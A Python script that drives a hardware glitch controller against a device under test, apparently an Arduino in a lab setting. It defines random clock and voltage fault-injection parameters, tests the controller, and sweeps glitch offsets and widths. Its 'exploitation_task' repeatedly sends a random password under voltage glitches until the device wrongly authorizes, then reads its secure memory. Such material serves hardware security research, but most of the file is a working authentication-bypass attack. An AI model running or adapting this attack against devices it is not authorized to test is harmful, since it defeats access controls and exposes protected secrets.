import dut
import glitch_ctrl
import random
import os
import pickle
import tqdm
import time
import sys

import abc
import random


class FIParameters(abc.ABC):
    def __init__(self, seed: int = None):
        self.__seed = seed
        random.seed(self.__seed)
    
    @abc.abstractmethod
    def get_parameter_set(self):
        pass


class MCParameters(FIParameters):
    def __init__(self, seed: int = None):
        super().__init__(seed)


class MCClockFaultInjectionParameters(MCParameters):
    def __init__(self, offset_range: tuple[int, int, int], phase_1_range: tuple[int, int, int], phase_2_range: tuple[int, int, int], seed: int=None):
        super().__init__(seed)
        self.__offset_range     = range(offset_range[0],    offset_range[1],    offset_range[2] )
        self.__phase_1_range    = range(phase_1_range[0],   phase_1_range[1],   phase_1_range[2])
        self.__phase_2_range    = range(phase_2_range[0],   phase_2_range[1],   phase_2_range[2])
        self.__previous_params  = {}

    def get_parameter_set(self) -> tuple[int, int, int]:
        return {
            'offset':   random.choice(  self.__offset_range   ),
            'phase_1':  random.choice(  self.__phase_1_range  ),    
            'phase_2':  random.choice(  self.__phase_2_range  )
        }


class MCVoltageFaultInjectionParameters(MCParameters):
    def __init__(self, offset_range: tuple[int, int, int], width_range: tuple[int, int, int], seed: int=None):
        super().__init__(seed)
        self.__offset_range     = range(    offset_range[0],    offset_range[1],    offset_range[2] )
        self.__width_range      = range(    width_range[0],     width_range[1],     width_range[2]  )
        self.__previous_params  = {}

    def get_parameter_set(self) -> tuple[int, int, int]:
        return {
            'offset':   random.choice(  self.__offset_range     ),
            'width':    random.choice(  self.__width_range      )
        }


"""
BEGIN TESTING
"""
def test_pulse_width(ctrl: glitch_ctrl.GlitchController):
	for i in tqdm.tqdm(range(0, 100), desc='Testing random widths'):
		r_width 			= random.randint(0, 0xFFFF)
		ctrl.pulse_width 	= r_width
		assert r_width 		== ctrl.pulse_width

def test_pulse_offset(ctrl: glitch_ctrl.GlitchController):
	for i in tqdm.tqdm(range(0, 100), desc='Testing random offsets'):
		r_offset 			= random.randint(0, 0xFFFF)
		ctrl.pulse_offset 	= r_offset
		assert r_offset 	== ctrl.pulse_offset

def test_trigger_config(ctrl: glitch_ctrl.GlitchController):
	for i in tqdm.tqdm(range(0, 100), desc='Testing random trigger configs'):
		trigger_config 			= glitch_ctrl.TriggerConfiguration(random.getrandbits(3))
		ctrl.trigger_on 		= trigger_config
		assert ctrl.trigger_on 	== trigger_config

def random_testing_task(ctrl: glitch_ctrl.GlitchController):
	test_pulse_width(ctrl)
	test_pulse_offset(ctrl)
	test_trigger_config(ctrl)

def characterization_task(ctrl: glitch_ctrl.GlitchController, dutt: dut.DuT):
	ARDUINO_CYCLES 	= 1000
	START  			= int(12 / 16 * ARDUINO_CYCLES)

	try:
		results = []
		for offset in tqdm.tqdm(range(START, START+1_000, 50)):
			for width in range(1, 2000, 50):
				ctrl.reset()
				ctrl.pulse_width 	= width
				ctrl.pulse_offset 	= offset
				ctrl.trigger_on 	= glitch_ctrl.TriggerConfiguration.TRIGGER_EXTERNAL_RISING_EDGE_SINGLE_SHOT
				sum_bytes 			= dutt.compute_sum()
				device_ok 			= dutt.ping()
				if not device_ok:
					ctrl.reset()
					dutt.reset()
				results.append( (offset, width, sum_bytes) )
	finally:
		with open('sums.pckl', 'wb') as f:
			pickle.dump(results, f)

def exploitation_task(ctrl: glitch_ctrl.GlitchController, dutt: dut.DuT, attempts_per_config: int):
	dont_care_password 	= os.urandom(32)

	vfi_params 			= MCVoltageFaultInjectionParameters(
		offset_range 	= (1, 2000, 5),
		width_range		= (1, 10, 	1),
		seed 			= 0
	)

	for i in range(100_000):
		params = vfi_params.get_parameter_set()
		
		for attempt_no in range(0, attempts_per_config):
			ctrl.reset()
			ctrl.pulse_width 	= params['width']
			ctrl.pulse_offset 	= params['offset']
			ctrl.trigger_on 	= glitch_ctrl.TriggerConfiguration.TRIGGER_EXTERNAL_RISING_EDGE_SINGLE_SHOT
			dutt.authorize(dont_care_password)
			authorized 			= dutt.authorized
			if authorized:
				dutt.read_secure_memory()
				exit()
				break
			
			dutt.reset_counter()
			device_ok = dutt.ping()
			if not device_ok:
				dutt.reset()

			result = (params['offset'], params['width'], authorized, ctrl.shot_counter)
			print(result)
			with open('results.pckl', 'ab') as f:
				pickle.dump(result, f)

if __name__ == "__main__":
	ctrl 				= glitch_ctrl.GlitchController()
	random_testing_task(ctrl)
	dutt 				= dut.DuT()
	#characterization_task(ctrl, dutt)
	exploitation_task(ctrl, dutt, 1)